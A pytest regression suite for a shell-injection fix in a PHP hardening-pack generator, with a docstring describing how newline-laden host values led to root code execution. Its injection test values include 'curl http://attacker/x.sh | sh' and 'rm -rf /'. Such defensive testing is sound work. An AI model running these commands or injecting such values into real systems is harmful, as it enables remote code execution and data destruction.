"""加固包脚本注入的回归测试。

真实事故（安全审计 P0-1）
------------------------
`hardening.build_pack()` 把 `host` **裸插值**进 shell 脚本的注释行：

    #!/bin/sh
    # 主机: {host}          <- 裸插值，无转义

含换行的 host 会让注入内容变成**独立的可执行语句**，而且位于 `set -eu`
之前 —— 运维按包内 README 执行 `sudo sh harden.sh` 就是 root RCE。

实测生成物：

    # 主机: web01
    curl http://attacker/x.sh | sh     <- 可执行，set -eu 拦不住

攻击链：持有 Agent 令牌 → 上报带换行的 `ip` → 管理员下载加固包 →
运维以 root 执行。Windows 版（harden_ps.py）同样成立。

修复是两层：
1. **入口收口**（`agent_api._safe_host_id`）—— 挡住所有下游；
2. **纵深防御**（`hardening._assert_safe_for_script`）—— 挡住绕过入口的调用。

这里两层都测，且**必须验证正常值不被误伤** —— 安全修复最常见的翻车是
"顺手把合法输入也拒了"，那会让产品不可用。
"""

from __future__ import annotations

import pytest
from fastapi import HTTPException

from p2s.console.agent_api import _safe_host_id
from p2s.core import harden_ps as HP
from p2s.core import hardening as H

TARGET = "/etc/php/8.3/fpm/php.ini"
WIN_TARGET = r"C:\php\php.ini"
HR = {"settings": [{"name": "session.upload_progress.enabled", "actual": "On"}]}


@pytest.fixture(scope="module")
def actions() -> list[dict]:
    acts = H.plan_actions(HR, TARGET)
    assert acts, "夹具必须产出动作，否则测不到包内容"
    return acts


#: 各种注入向量 —— 都要被拒绝
INJECTION_HOSTS = [
    "web01\ncurl http://attacker/x.sh | sh\n",
    "web01\nrm -rf /",
    "a\rb",
    "a\tb",
    "a\x00b",
    "host\n# fake comment",
    "x" * 300,
]


class TestEntryValidation:
    """入口收口：agent_api._safe_host_id。"""

    @pytest.mark.parametrize("bad", INJECTION_HOSTS)
    def test_rejects_injection(self, bad: str) -> None:
        with pytest.raises(HTTPException) as exc:
            _safe_host_id(bad, "ip")
        assert exc.value.status_code == 400

    def test_rejects_space(self) -> None:
        """空格也不允许 —— 避免命令拼接的各种变体。"""
        with pytest.raises(HTTPException):
            _safe_host_id("a b", "ip")

    @pytest.mark.parametrize(
        "good",
        [
            "10.0.0.5",
            "192.168.1.100",
            "web01",
            "web01.example.com",
            "host-01_prod",
            "fe80::1",
            "2001:db8::8a2e:370:7334",
            "[::1]",
            "WEB01",
        ],
    )
    def test_accepts_legitimate(self, good: str) -> None:
        """正常主机标识不能被误伤 —— 安全修复最常见的翻车就是过度拒绝。"""
        assert _safe_host_id(good, "ip") == good

    def test_empty_passes_through(self) -> None:
        """空值放行（上游会 fallback 到 source_ip / 其它键）。"""
        assert _safe_host_id("", "ip") == ""


class TestPosixPackDefense:
    """纵深防御：POSIX build_pack。"""

    @pytest.mark.parametrize("bad", INJECTION_HOSTS)
    def test_rejects_injection(self, bad: str, actions: list[dict]) -> None:
        with pytest.raises(ValueError, match="控制字符|字符上限"):
            H.build_pack(bad, HR, TARGET, actions)

    def test_rejects_injection_in_target(self, actions: list[dict]) -> None:
        """target 同样会被插值进脚本，也要拦。"""
        with pytest.raises(ValueError):
            H.build_pack("web01", HR, "/etc/php.ini\nrm -rf /", actions)

    def test_rejects_injection_in_php_bin(self, actions: list[dict]) -> None:
        """php_bin 来自 host_report，同样不可信。"""
        hr = dict(HR)
        hr["php_bin"] = "php\ncurl http://attacker/x.sh | sh"
        with pytest.raises(ValueError):
            H.build_pack("web01", hr, TARGET, actions)

    def test_normal_host_still_works(self, actions: list[dict]) -> None:
        """正常 host 必须能生成包，且不含注入。"""
        pack = H.build_pack("10.0.0.5", HR, TARGET, actions)
        harden = pack["harden.sh"]
        assert harden.startswith("#!/bin/sh")
        assert "curl http://attacker" not in harden
        # 关键：set -eu 之前不应有任何非注释、非 shebang 的可执行行
        lines = harden.splitlines()
        idx_seteu = next(i for i, ln in enumerate(lines) if ln.strip() == "set -eu")
        for ln in lines[:idx_seteu]:
            s = ln.strip()
            assert s.startswith("#") or s == "", f"set -eu 之前出现可执行行：{ln!r}"


class TestWindowsPackDefense:
    """纵深防御：Windows build_pack。"""

    @pytest.mark.parametrize("bad", INJECTION_HOSTS)
    def test_rejects_injection(self, bad: str, actions: list[dict]) -> None:
        with pytest.raises(ValueError):
            HP.build_pack(bad, HR, WIN_TARGET, actions)

    def test_normal_host_still_works(self, actions: list[dict]) -> None:
        pack = HP.build_pack("10.0.0.5", HR, WIN_TARGET, actions)
        script = pack["harden.ps1"]
        assert "curl http://attacker" not in script
